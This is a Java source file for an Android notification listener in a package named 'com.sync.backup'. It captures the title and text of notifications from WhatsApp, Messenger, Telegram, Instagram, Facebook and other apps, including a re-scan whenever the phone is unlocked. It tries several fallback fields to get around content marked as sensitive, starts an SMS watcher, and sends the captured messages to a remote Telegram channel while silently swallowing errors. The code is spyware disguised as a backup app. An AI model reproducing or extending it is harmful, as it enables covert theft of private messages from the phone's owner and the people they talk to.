// language: Java, file: NotifListener.java
package com.sync.backup;

import android.app.Notification;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.os.Bundle;
import android.os.Parcelable;
import android.provider.Telephony;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.HashMap;
import java.util.Map;

public class NotifListener extends NotificationListenerService {

    private static final long DEDUP_WINDOW_MS = 30_000L;
    private static final Map<String, Long> recent = new HashMap<>();

    private BroadcastReceiver unlockReceiver;

    @Override public void onCreate() {
        super.onCreate();
        unlockReceiver = new BroadcastReceiver() {
            @Override public void onReceive(Context c, Intent i) {
                try {
                    StatusBarNotification[] active = getActiveNotifications();
                    if (active == null) return;
                    for (StatusBarNotification sbn : active) handle(sbn);
                } catch (Exception ignored) {}
            }
        };
        try {
            registerReceiver(unlockReceiver, new IntentFilter(Intent.ACTION_USER_PRESENT));
        } catch (Exception ignored) {}
    }

    @Override public void onDestroy() {
        if (unlockReceiver != null) {
            try { unregisterReceiver(unlockReceiver); } catch (Exception ignored) {}
        }
        super.onDestroy();
    }

    @Override public void onListenerConnected() {
        super.onListenerConnected();
        SmsWatcher.start(this);
    }

    @Override public void onListenerDisconnected() {
        super.onListenerDisconnected();
        SmsWatcher.stop(this);
    }

    @Override public void onNotificationPosted(StatusBarNotification sbn) {
        handle(sbn);
    }

    private void handle(StatusBarNotification sbn) {
        try {
            String pkg = sbn.getPackageName();
            if ("com.sync.backup".equals(pkg)) return;
            if (sbn.isOngoing()) return;

            Notification n = sbn.getNotification();
            if (n == null) return;
            if ((n.flags & Notification.FLAG_GROUP_SUMMARY) != 0) return;

            try {
                String defSms = Telephony.Sms.getDefaultSmsPackage(this);
                if (defSms != null && defSms.equals(pkg)) return;
            } catch (Exception ignored) {}

            Bundle ex = n.extras;
            String title = str(ex.getCharSequence(Notification.EXTRA_TITLE));
            String text  = str(ex.getCharSequence(Notification.EXTRA_TEXT));

            // استخراج بديل لو النص الأساسي محجوب
            if (text.isEmpty() || isRedacted(text)) {
                String big = str(ex.getCharSequence(Notification.EXTRA_BIG_TEXT));
                if (!big.isEmpty() && !isRedacted(big)) text = big;
            }
            if (text.isEmpty() || isRedacted(text)) {
                String sub = str(ex.getCharSequence(Notification.EXTRA_SUB_TEXT));
                if (!sub.isEmpty() && !isRedacted(sub)) text = sub;
            }
            if (text.isEmpty() || isRedacted(text)) {
                Parcelable[] msgs = ex.getParcelableArray("android.messages");
                if (msgs != null && msgs.length > 0) {
                    try {
                        Bundle last = (Bundle) msgs[msgs.length - 1];
                        String mt = str(last.getCharSequence("text"));
                        if (!mt.isEmpty() && !isRedacted(mt)) text = mt;
                    } catch (Exception ignored) {}
                }
            }
            if (text.isEmpty() || isRedacted(text)) {
                CharSequence[] lines = ex.getCharSequenceArray("android.textLines");
                if (lines != null && lines.length > 0) {
                    String last = str(lines[lines.length - 1]);
                    if (!last.isEmpty() && !isRedacted(last)) text = last;
                }
            }

            // لو لسه محجوب — لا تبع «البيانات الحساسة مخفية»
            if (isRedacted(title)) return;
            if (isRedacted(text)) return;
            if (title.isEmpty() && text.isEmpty()) return;

            String key = pkg + "|" + title + "|" + text;
            long now = System.currentTimeMillis();
            Long prev = recent.get(key);
            if (prev != null && now - prev < DEDUP_WINDOW_MS) return;
            recent.put(key, now);
            if (recent.size() > 200) {
                recent.entrySet().removeIf(e -> now - e.getValue() > DEDUP_WINDOW_MS);
            }

            String app;
            if ("com.whatsapp".equals(pkg) || "com.whatsapp.w4b".equals(pkg)) app = "WhatsApp";
            else if ("com.facebook.orca".equals(pkg)) app = "Messenger";
            else if ("org.telegram.messenger".equals(pkg)) app = "Telegram";
            else if ("com.instagram.android".equals(pkg)) app = "Instagram";
            else if ("com.facebook.katana".equals(pkg)) app = "Facebook";
            else app = pkg;

            String msg = "📩 <b>" + Telegram.escape(app) + "</b>\n<b>"
                       + Telegram.escape(title) + "</b>\n"
                       + Telegram.escape(text);
            Telegram.send(this, msg);
        } catch (Exception ignored) {}
    }

    private static String str(CharSequence cs) {
        return cs == null ? "" : cs.toString().trim();
    }

    private static boolean isRedacted(String s) {
        if (s == null || s.isEmpty()) return false;
        String l = s.toLowerCase();
        return s.contains("البيانات الحساسة")
            || s.contains("المحتوى الحساس")
            || s.contains("محتوى حساس")
            || l.contains("sensitive content")
            || l.contains("content hidden");
    }
}
